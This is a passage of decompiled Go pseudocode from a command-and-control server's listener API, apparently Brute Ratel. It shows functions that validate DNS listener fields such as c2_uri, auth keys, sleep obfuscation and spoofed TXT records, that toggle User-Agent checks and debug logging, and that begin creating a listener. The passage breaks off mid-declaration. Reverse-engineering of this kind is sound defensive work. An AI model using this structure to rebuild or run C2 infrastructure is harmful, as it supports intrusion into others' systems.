
/* ---- main.returnError  @ ./brute_listener_api.go:120  ---- */
// main.returnError
__int64 __golang main.returnError(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  _QWORD *v3; // rax
  void *v4; // rdx
  _QWORD *v5; // rax
  void *v6; // rcx
  string **v7; // rax
  string *v8; // rdx
  void **v9; // r11
  __int64 result; // rax
  __int64 v11; // [rsp+18h] [rbp-40h]
  __int64 v12; // [rsp+28h] [rbp-30h]
  _QWORD v13[3]; // [rsp+40h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+58h] [rbp+0h] BYREF
  __int64 v15; // [rsp+60h] [rbp+8h]
  __int64 v16; // [rsp+60h] [rbp+8h]
  __int64 v17; // [rsp+68h] [rbp+10h]
  __int64 v18; // [rsp+68h] [rbp+10h]
  `[1]string` *`p_[1]string`; // 0:^58.8
  `struct { F uintptr; .autotmp_14 string }` *`p_struct { F uintptr; .autotmp_14 string }`; // 0:rax.8
  _2__QWORDs v21; // 0:kr20_16.16
  _2__QWORDs v22; // 0:kr30_16.16
  _2__QWORDs v23; // 0:kr60_16.16
  _3__QWORDs v24; // 0:kr00_24.24
  _3__QWORDs v25; // 0:kr40_24.24

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v2 + 16) )
  {
    v16 = a1;
    v18 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v16;
    a2 = v18;
  }
  v15 = a1;
  v17 = a2;
  v11 = runtime.makemap_small(a1);
  v3 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v11, "statusCode", 10);
  *v3 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v4 = (void *)v3[1];
    *runtime.gcWriteBarrier1() = v4;
  }
  v3[1] = &unk_910AE0;
  v5 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v11, "error", 5);
  *v5 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v6 = (void *)v5[1];
    *runtime.gcWriteBarrier1() = v6;
  }
  v5[1] = &off_910DE0;
  v24 = `encoding/json.Marshal`(&`RTYPE_map[string]interface {}`, v11);
  v12 = (*(__int64 (__golang **)(__int64))(v15 + 24))(v17);
  v21 = `net/textproto.CanonicalMIMEHeaderKey`("Content-Type", 12);
  `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*`p_[1]string`)[0].len = 16;
  (*`p_[1]string`)[0].str = (uint8 *)"application/json";
  v7 = (string **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v12, v21._0, v21._1);
  v7[1] = (string *)&unk_1;
  v7[2] = (string *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v9 = runtime.gcWriteBarrier2();
    v8 = (string *)`p_[1]string`;
    *v9 = `p_[1]string`;
    v9[1] = *v7;
  }
  else
  {
    v8 = (string *)`p_[1]string`;
  }
  *v7 = v8;
  v25 = ((_3__QWORDs (__golang *)(__int64, _QWORD, _QWORD, _QWORD))*(_QWORD *)(v15 + 32))(v17, v24._0, v24._1, v24._2);
  result = v25._0;
  if ( v25._1 != 0 )
  {
    v23 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v25._1 + 24LL))(v25._2);
    v13[0] = &RTYPE_string;
    v13[1] = runtime.convTstring(v23._0, v23._1);
    v22 = fmt.Sprintf("Websocket error: %s", 19, v13, 1, 1);
    `p_struct { F uintptr; .autotmp_14 string }` = (`struct { F uintptr; .autotmp_14 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_14 string }`);
    `p_struct { F uintptr; .autotmp_14 string }`->.F = (uintptr)main.returnError.func1;
    `p_struct { F uintptr; .autotmp_14 string }`->.autotmp_14.len = v22._1;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = (void *)v22._0;
    `p_struct { F uintptr; .autotmp_14 string }`->.autotmp_14.str = (uint8 *)v22._0;
    return runtime.newproc(`p_struct { F uintptr; .autotmp_14 string }`);
  }
  return result;
}


/* ---- main.returnError.func1  @ ./brute_listener_api.go:129  ---- */


/* ---- main.interface2slice  @ ./brute_listener_api.go:133  ---- */
// main.interface2slice
void *__golang main.interface2slice(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  __int64 v3; // rdx
  __int64 v4; // r9
  __int64 v5; // rax
  __int64 i; // rcx
  __int64 v7; // r8
  __int64 v8; // rcx
  void **v9; // r10
  void *v10; // r9
  void *v11; // r10
  void **v12; // r11
  __int64 v13; // rax
  unsigned __int64 v14; // rcx
  void *v15; // rdx
  __int64 v16; // rbx
  __int64 v17; // rax
  void *v18; // r8
  __int64 v19; // rdx
  __int64 v20; // r9
  void **v21; // r11
  __int64 v23; // [rsp+50h] [rbp-128h]
  __int64 v24; // [rsp+58h] [rbp-120h]
  __int64 v25; // [rsp+60h] [rbp-118h]
  unsigned __int64 v26; // [rsp+68h] [rbp-110h]
  __int64 v27; // [rsp+70h] [rbp-108h]
  __int64 v28; // [rsp+70h] [rbp-108h]
  __int64 v29; // [rsp+78h] [rbp-100h]
  __int64 v30; // [rsp+80h] [rbp-F8h]
  void *v31; // [rsp+88h] [rbp-F0h]
  _QWORD v32[3]; // [rsp+90h] [rbp-E8h] BYREF
  __int128 v33; // [rsp+A8h] [rbp-D0h] BYREF
  __int128 v34; // [rsp+B8h] [rbp-C0h]
  __int128 v35; // [rsp+C8h] [rbp-B0h]
  _QWORD v36[20]; // [rsp+D8h] [rbp-A0h] BYREF
  __int64 v37; // [rsp+180h] [rbp+8h]
  __int64 v38; // [rsp+188h] [rbp+10h]
  _2__QWORDs v39; // 0:kr00_16.16

  while ( (unsigned __int64)v32 <= *(_QWORD *)(v2 + 16) )
  {
    v37 = a1;
    v38 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v37;
    a2 = v38;
  }
  if ( a1 != 0 )
  {
    v32[1] = a1;
    v32[2] = a2;
    v3 = a1;
    v4 = *(_BYTE *)(a1 + 23) & 0x1F;
    if ( (*(_BYTE *)(a1 + 23) & 0x20) == 0 )
      v4 |= 0x80uLL;
  }
  else
  {
    v4 = 0;
    v3 = 0;
    a2 = 0;
  }
  v39 = reflect.valueInterface(v3, a2, v4, 1);
  if ( (RTYPE *)v39._0 != &`RTYPE_[]interface {}` )
    runtime.panicdottypeE(v39._0, &`RTYPE_[]interface {}`, &`RTYPE_interface {}`);
  v24 = *(_QWORD *)(v39._1 + 8LL);
  v29 = *(_QWORD *)v39._1;
  v5 = runtime.makeslice(&RTYPE_string, v24, v24);
  for ( i = 0; i < v24; i = v7 + 1 )
  {
    v7 = i;
    v8 = 16 * i;
    v9 = *(void ***)(v29 + v8 + 8);
    if ( *(RTYPE **)(v29 + v8) != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)(v29 + v8), &RTYPE_string, &`RTYPE_interface {}`);
    v10 = v9[1];
    v11 = *v9;
    *(_QWORD *)(v5 + v8 + 8) = v10;
    if ( dword_B89DB0 != 0 )
    {
      v12 = runtime.gcWriteBarrier2();
      *v12 = v11;
      v12[1] = *(void **)(v5 + v8);
    }
    *(_QWORD *)(v5 + v8) = v11;
  }
  v32[0] = v5;
  v33 = 0;
  v34 = 0;
  v35 = 0;
  memset(v36, 0, 152);
  *(_QWORD *)&v34 = v36;
  HIDWORD(v33) = runtime.fastrand();
  v13 = 0;
  v14 = 0;
  v15 = &unk_B89820;
  v16 = 0;
  while ( v13 < v24 )
  {
    v26 = v14;
    v25 = v16;
    v30 = (__int64)v15;
    v23 = v13;
    v27 = 16 * v13;
    if ( *(_BYTE *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]bool`,
                     &v33,
                     *(_QWORD *)(v32[0] + 16 * v13),
                     *(_QWORD *)(v32[0] + 16 * v13 + 8)) != 0 )
    {
      v14 = v26;
      v16 = v25;
      v17 = v30;
    }
    else
    {
      *(_BYTE *)runtime.mapassign_faststr(
                  &`RTYPE_map[string]bool`,
                  &v33,
                  *(_QWORD *)(v32[0] + v27),
                  *(_QWORD *)(v32[0] + v27 + 8)) = 1;
      v16 = v25 + 1;
      v18 = *(void **)(v32[0] + v27);
      v19 = *(_QWORD *)(v32[0] + v27 + 8);
      v14 = v26;
      if ( v26 < v25 + 1 )
      {
        v31 = *(void **)(v32[0] + v27);
        v28 = *(_QWORD *)(v32[0] + v27 + 8);
        v17 = runtime.growslice(1, &RTYPE_string);
        v19 = v28;
        v18 = v31;
      }
      else
      {
        v17 = v30;
      }
      v20 = 16 * (v16 - 1);
      *(_QWORD *)(v17 + v20 + 8) = v19;
      if ( dword_B89DB0 != 0 )
      {
        v21 = runtime.gcWriteBarrier2();
        *v21 = v18;
        v21[1] = *(void **)(v17 + v20);
      }
      *(_QWORD *)(v17 + v20) = v18;
    }
    v15 = (void *)v17;
    v13 = v23 + 1;
  }
  return v15;
}


/* ---- main.verify_dns_listener_fields  @ ./brute_listener_api.go:162  ---- */
// main.verify_dns_listener_fields
_BOOL8 __golang main.verify_dns_listener_fields(__int64 a1)
{
  __int64 v1; // r14
  RTYPE *v2; // rdx
  bool v3; // zf
  __int64 v4; // rdx
  __int64 v5; // rbx
  __int64 v7; // rdx
  RTYPE *v8; // rdx
  _QWORD *v9; // rsi
  __int64 v10; // rbx
  RTYPE *v11; // rax
  __int64 v12; // r10
  _QWORD *v13; // rax
  __int64 v14; // rbx
  __int64 v15; // rbx
  RTYPE *v16; // [rsp+30h] [rbp-A0h]
  RTYPE *v17; // [rsp+38h] [rbp-98h]
  _QWORD *v18; // [rsp+40h] [rbp-90h]
  _QWORD *v19; // [rsp+48h] [rbp-88h]
  __int64 v20; // [rsp+50h] [rbp-80h]
  _QWORD v21[2]; // [rsp+58h] [rbp-78h] BYREF
  _QWORD v22[13]; // [rsp+68h] [rbp-68h] BYREF
  __int64 v23; // [rsp+D8h] [rbp+8h]
  __QWORD__BYTE v24; // 0:kr00_16.16
  __QWORD__BYTE v25; // 0:kr10_16.16
  __QWORD__BYTE v26; // 0:kr20_16.16
  __QWORD__BYTE v27; // 0:kr30_16.16
  __QWORD__BYTE v28; // 0:kr40_16.16
  __QWORD__BYTE v29; // 0:kr50_16.16
  __QWORD__BYTE v30; // 0:kr60_16.16
  __QWORD__BYTE v31; // 0:kr70_16.16
  __QWORD__BYTE v32; // 0:kr80_16.16
  __QWORD__BYTE v33; // 0:kr90_16.16
  __QWORD__BYTE v34; // 0:krA0_16.16
  __QWORD__BYTE v35; // 0:krB0_16.16
  __QWORD__BYTE v36; // 0:krD0_16.16
  __QWORD__BYTE v37; // 0:krE0_16.16
  __QWORD__BYTE v38; // 0:krF0_16.16
  __QWORD__BYTE v39; // 0:kr100_16.16
  __QWORD__BYTE v40; // 0:kr110_16.16
  __QWORD__BYTE v41; // 0:kr120_16.16
  __QWORD__BYTE v42; // 0:kr130_16.16
  __QWORD__BYTE v43; // 0:kr140_16.16

  while ( (unsigned __int64)&v22[5] <= *(_QWORD *)(v1 + 16) )
  {
    v23 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v23;
  }
  v24 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, a1, "listener", 8);
  if ( v24._1 == 0 )
    return false;
  v2 = *(RTYPE **)v24._0;
  if ( *(_QWORD *)v24._0 == 0 )
    return false;
  v3 = v2 == &`RTYPE_map[string]interface {}`;
  if ( v2 == &`RTYPE_map[string]interface {}` )
    v4 = *(_QWORD *)(v24._0 + 8LL);
  else
    v4 = 0;
  if ( !v3 || v4 == 0 )
    return false;
  v20 = v4;
  v25 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v4, "host", 4);
  if ( v25._1 == 0 || *(_QWORD *)v25._0 == 0 )
    return false;
  v26 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "port", 4);
  if ( v26._1 == 0 || *(_QWORD *)v26._0 == 0 )
    return false;
  v18 = *(_QWORD **)(v26._0 + 8LL);
  v16 = *(RTYPE **)v26._0;
  v27 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, &unk_84C0FF, 3);
  if ( v27._1 == 0 || *(_QWORD *)v27._0 == 0 )
    return false;
  v28 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "os_type", 7);
  if ( v28._1 == 0 || *(_QWORD *)v28._0 == 0 )
    return false;
  v29 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "die_offline", 11);
  if ( v29._1 == 0 || *(_QWORD *)v29._0 == 0 )
    return false;
  v30 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "c2_uri", 6);
  if ( v30._1 == 0 || *(_QWORD *)v30._0 == 0 )
    return false;
  v31 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "listener_name", 13);
  if ( v31._1 == 0 || *(_QWORD *)v31._0 == 0 )
    return false;
  v17 = *(RTYPE **)v31._0;
  v19 = *(_QWORD **)(v31._0 + 8LL);
  v32 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "is_random", 9);
  if ( v32._1 == 0 || *(_QWORD *)v32._0 == 0 )
    return false;
  v33 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "c2_authkeys", 11);
  if ( v33._1 == 0 || *(_QWORD *)v33._0 == 0 )
    return false;
  v34 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "auth_count", 10);
  if ( v34._1 == 0 || *(_QWORD *)v34._0 == 0 )
    return false;
  v35 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "auth_type", 9);
  if ( v35._1 == 0 || *(_QWORD *)v35._0 == 0 )
    return false;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  if ( v17 != &RTYPE_string )
    runtime.panicdottypeE(v17, &RTYPE_string, &`RTYPE_interface {}`);
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, *v19, v19[1])._1 != 0 )
  {
    v5 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v5 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v5);
    return false;
  }
  else
  {
    if ( qword_B59100 != 0 )
      v7 = *(_QWORD *)qword_B59100;
    else
      v7 = 0;
    if ( v7 != 0 )
    {
      memset(v22, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59100, v22);
      v8 = v16;
      v9 = v18;
      while ( v22[0] != 0 )
      {
        v10 = *(_QWORD *)(v22[1] + 8LL);
        if ( v8 != &RTYPE_string )
          runtime.panicdottypeE(v8, &RTYPE_string, &`RTYPE_interface {}`);
        v11 = *(RTYPE **)v22[1];
        v12 = v9[1];
        v21[0] = *v9;
        v21[1] = v12;
        if ( v11 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(v11, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v10, "port", 4);
        if ( (RTYPE *)*v13 == &RTYPE_string && (unsigned __int8)runtime.efaceeq(*v13, v13[1], v21) != 0 )
        {
          v14 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
          if ( (_DWORD)v14 != 0 )
            `sync.(*Mutex).unlockSlow`(&stru_B898E8, v14);
          return false;
        }
        runtime.mapiternext(v22);
        v8 = v16;
        v9 = v18;
      }
    }
    v15 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v15 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v15);
    v36 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "dns_interval", 12);
    if ( v36._1 != 0 && *(_QWORD *)v36._0 != 0 )
    {
      v37 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "dnshost-lntdll", 7);
      if ( v37._1 != 0 && *(_QWORD *)v37._0 != 0 )
      {
        v38 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "spoofTxt", 8);
        if ( v38._1 != 0 && *(_QWORD *)v38._0 != 0 )
        {
          v39 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "checkinA", 8);
          if ( v39._1 != 0 && *(_QWORD *)v39._0 != 0 )
          {
            v40 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "idleA", 5);
            if ( v40._1 != 0 && *(_QWORD *)v40._0 != 0 )
            {
              v41 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "rotational_host", 15);
              if ( v41._1 != 0 && *(_QWORD *)v41._0 != 0 )
              {
                v42 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "useragent", 9);
                if ( v42._1 != 0 && *(_QWORD *)v42._0 != 0 )
                {
                  v43 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v20, "obfsleep", 8);
                  return v43._1 != 0 && *(_QWORD *)v43._0 != 0;
                }
                else
                {
                  return false;
                }
              }
              else
              {
                return false;
              }
            }
            else
            {
              return false;
            }
          }
          else
          {
            return false;
          }
        }
        else
        {
          return false;
        }
      }
      else
      {
        return false;
      }
    }
    else
    {
      return false;
    }
  }
}


/* ---- main.br_validate_useragent  @ ./brute_listener_api.go:282  ---- */
// main.br_validate_useragent
__int64 __golang main.br_validate_useragent(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  _QWORD *v3; // rax
  void *v4; // rdx
  _QWORD *v5; // rax
  void *v6; // rcx
  _QWORD *v7; // rax
  __int64 v8; // rcx
  void **v9; // r11
  _QWORD *v10; // rax
  void *v11; // rcx
  __int64 v12; // rbx
  __int64 v14; // [rsp+0h] [rbp-28h]
  __int64 v15; // [rsp+0h] [rbp-28h]
  __int64 v16; // [rsp+8h] [rbp-20h]
  __int64 v17; // [rsp+10h] [rbp-18h]
  __int64 v18; // [rsp+18h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+28h] [rbp+0h] BYREF
  __int64 v20; // [rsp+30h] [rbp+8h]
  __int64 v21; // [rsp+38h] [rbp+10h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v2 + 16) )
  {
    v20 = a1;
    v21 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v20;
    a2 = v21;
  }
  v18 = a2;
  v14 = a1;
  v16 = runtime.makemap_small(a1);
  v3 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v16, "access", 6);
  *v3 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v4 = (void *)v3[1];
    *runtime.gcWriteBarrier1() = v4;
  }
  v3[1] = &unk_B2D6C8;
  v5 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v16, "status", 6);
  *v5 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v6 = (void *)v5[1];
    *runtime.gcWriteBarrier1() = v6;
  }
  v5[1] = &unk_B2D6C8;
  v17 = runtime.convT64(v14);
  v7 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v16, "task", 4);
  *v7 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v9 = runtime.gcWriteBarrier2();
    v8 = v17;
    *v9 = (void *)v17;
    v9[1] = (void *)v7[1];
  }
  else
  {
    v8 = v17;
  }
  v7[1] = v8;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  if ( byte_B89828 != 0 )
  {
    byte_B89828 = 0;
    runtime.newproc(off_8956A8);
  }
  else
  {
    byte_B89828 = 1;
    runtime.newproc(&off_8956B0);
  }
  v15 = (unsigned __int8)byte_B89828;
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v16, "enabled", 7);
  *v10 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v11 = (void *)v10[1];
    *runtime.gcWriteBarrier1() = v11;
  }
  v10[1] = (char *)&unk_B2D6C0 + 8 * v15;
  v12 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v12 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v12);
  return main.write_websocket(v18, v16);
}


/* ---- main.br_validate_useragent.func1  @ ./brute_listener_api.go:291  ---- */
// main.br_validate_useragent.func1
__int64 __golang main.br_validate_useragent.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"User-Agent validation for listeners disabled", 44);
}


/* ---- main.br_validate_useragent.func2  @ ./brute_listener_api.go:294  ---- */
// main.br_validate_useragent.func2
__int64 __golang main.br_validate_useragent.func2(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"User-Agent validation for listeners enabled", 43);
}


/* ---- main.br_enabled_dns_debug  @ ./brute_listener_api.go:301  ---- */
// main.br_enabled_dns_debug
__int64 __golang main.br_enabled_dns_debug(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  _QWORD *v3; // rax
  void *v4; // rdx
  _QWORD *v5; // rax
  void *v6; // rcx
  _QWORD *v7; // rax
  __int64 v8; // rdx
  void **v9; // r11
  _QWORD *v10; // rax
  void *v11; // rcx
  __int64 v12; // rbx
  __int64 v14; // [rsp+0h] [rbp-28h]
  __int64 v15; // [rsp+0h] [rbp-28h]
  __int64 v16; // [rsp+8h] [rbp-20h]
  __int64 v17; // [rsp+10h] [rbp-18h]
  __int64 v18; // [rsp+18h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+28h] [rbp+0h] BYREF
  __int64 v20; // [rsp+30h] [rbp+8h]
  __int64 v21; // [rsp+38h] [rbp+10h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v2 + 16) )
  {
    v20 = a1;
    v21 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v20;
    a2 = v21;
  }
  v18 = a2;
  v14 = a1;
  v16 = runtime.makemap_small(a1);
  v3 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v16, "access", 6);
  *v3 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v4 = (void *)v3[1];
    *runtime.gcWriteBarrier1() = v4;
  }
  v3[1] = &unk_B2D6C8;
  v5 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v16, "status", 6);
  *v5 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v6 = (void *)v5[1];
    *runtime.gcWriteBarrier1() = v6;
  }
  v5[1] = &unk_B2D6C8;
  v17 = runtime.convT64(v14);
  v7 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v16, "task", 4);
  *v7 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v9 = runtime.gcWriteBarrier2();
    v8 = v17;
    *v9 = (void *)v17;
    v9[1] = (void *)v7[1];
  }
  else
  {
    v8 = v17;
  }
  v7[1] = v8;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  byte_B89829 = byte_B89829 == 0;
  v15 = (unsigned __int8)byte_B89829;
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v16, "debug", 5);
  *v10 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v11 = (void *)v10[1];
    *runtime.gcWriteBarrier1() = v11;
  }
  v10[1] = (char *)&unk_B2D6C0 + 8 * v15;
  if ( byte_B89829 != 0 )
    runtime.newproc(off_895638);
  else
    runtime.newproc(off_895640);
  v12 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v12 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v12);
  return main.write_websocket(v18, v16);
}


/* ---- main.br_enabled_dns_debug.func1  @ ./brute_listener_api.go:315  ---- */
// main.br_enabled_dns_debug.func1
__int64 __golang main.br_enabled_dns_debug.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"DNS debug logs enabled", 22);
}


/* ---- main.br_enabled_dns_debug.func2  @ ./brute_listener_api.go:317  ---- */
// main.br_enabled_dns_debug.func2
__int64 __golang main.br_enabled_dns_debug.func2(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"DNS debug logs disabled", 23);
}


/* ---- main.br_creatednslistener  @ ./brute_listener_api.go:323  ---- */
// main.br_creatednslistener
__int64 __golang main.br_creatednslistener(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  _QWORD *v13; // rax
  _QWORD *v14; // rax
  __int64 v15; // rdx
  __int64 v16; // rbx
  _QWORD *v17; // rax
  __int64 *v18; // rdx
  __int64 v19; // rsi
  __int64 v20; // rdx
  _QWORD *v21; // rax
  __int64 *v22; // rdx
  __int64 v23; // rsi
  __int64 v24; // rdx
  _QWORD *v25; // rax
  __int64 *v26; // rdx
  __int64 v27; // rsi
  __int64 v28; // rdx
  __int64 v29; // rdx
  __int64 v30; // rax
  __int64 v31; // rdx
  __int64 v32; // rax
  __int64 v33; // rdx
  __int64 v34; // rax
  __int64 v35; // rdx
  __int64 v36; // rax
  _QWORD *v37; // rax
  __int64 *v38; // rdx
  __int64 v39; // rsi
  __int64 v40; // rdx
  _QWORD *v41; // rax
  __int64 *v42; // rdx
  __int64 v43; // rsi
  __int64 v44; // rdx
  _QWORD *v45; // rax
  __int64 *v46; // rdx
  __int64 v47; // rsi
  __int64 v48; // rdx
  _QWORD *v49; // rax
  __int64 *v50; // rdx
  __int64 v51; // rsi
  __int64 v52; // rdx
  _QWORD *v53; // rax
  __int64 *v54; // rdx
  __int64 v55; // rsi
  __int64 v56; // rdx
  _QWORD *v57; // rax
  __int64 *v58; // rdx
  __int64 v59; // rsi
  __int64 v60; // rdx
  _QWORD *v61; // rax
  __int64 *v62; // rdx
  __int64 v63; // rsi
  __int64 v64; // rdx
  __int64 *v65; // rax
  __int64 *v66; // rax
  __int64 v67; // rax
  __int64 v68; // rax
  __int64 v69; // rax
  __int64 v70; // rax
  __int64 v71; // rax
  __int64 v72; // rbx
  __int64 v73; // rcx
  _QWORD *v74; // rax
  __int64 v75; // r12
  void **v76; // r11
  _QWORD *v77; // rax
  __int64 v78; // rdx
  void **v79; // r11
  _QWORD *v80; // rax
  __int64 v81; // rdx
  void **v82; // r11
  _QWORD *v83; // rax
  void *v84; // rsi
  _QWORD *v85; // rax
  __int64 v86; // rsi
  void **v87; // r11
  _QWORD *v88; // rax
  void *v89; // rsi
  _QWORD *v90; // rax
  void *v91; // rcx
  _QWORD *v92; // rax
  __int64 v93; // rdx
  void **v94; // r11
  _QWORD *v95; // rax
  __int64 v96; // rdx
  void **v97; // r11
  _QWORD *v98; // rax
  __int64 v99; // rdx
  void **v100; // r11
  _QWORD *v101; // rax
  __int64 v102; // rdx
  void **v103; // r11
  _QWORD *v104; // rax
  __int64 v105; // rdx
  void **v106; // r11
  _QWORD *v107; // rax
  __int64 v108; // rdx
  void **v109; // r11
  _QWORD *v110; // rax
  void *v111; // rcx
  _QWORD *v112; // rax
  __int64 v113; // rdx
  void **v114; // r11
  _QWORD *v115; // rax
  __int64 v116; // rdx
  void **v117; // r11
  _QWORD *v118; // rax
  __int64 v119; // rdx
  void **v120; // r11
  _QWORD *v121; // rax
  __int64 v122; // rdx
  void **v123; // r11
  _QWORD *v124; // rax
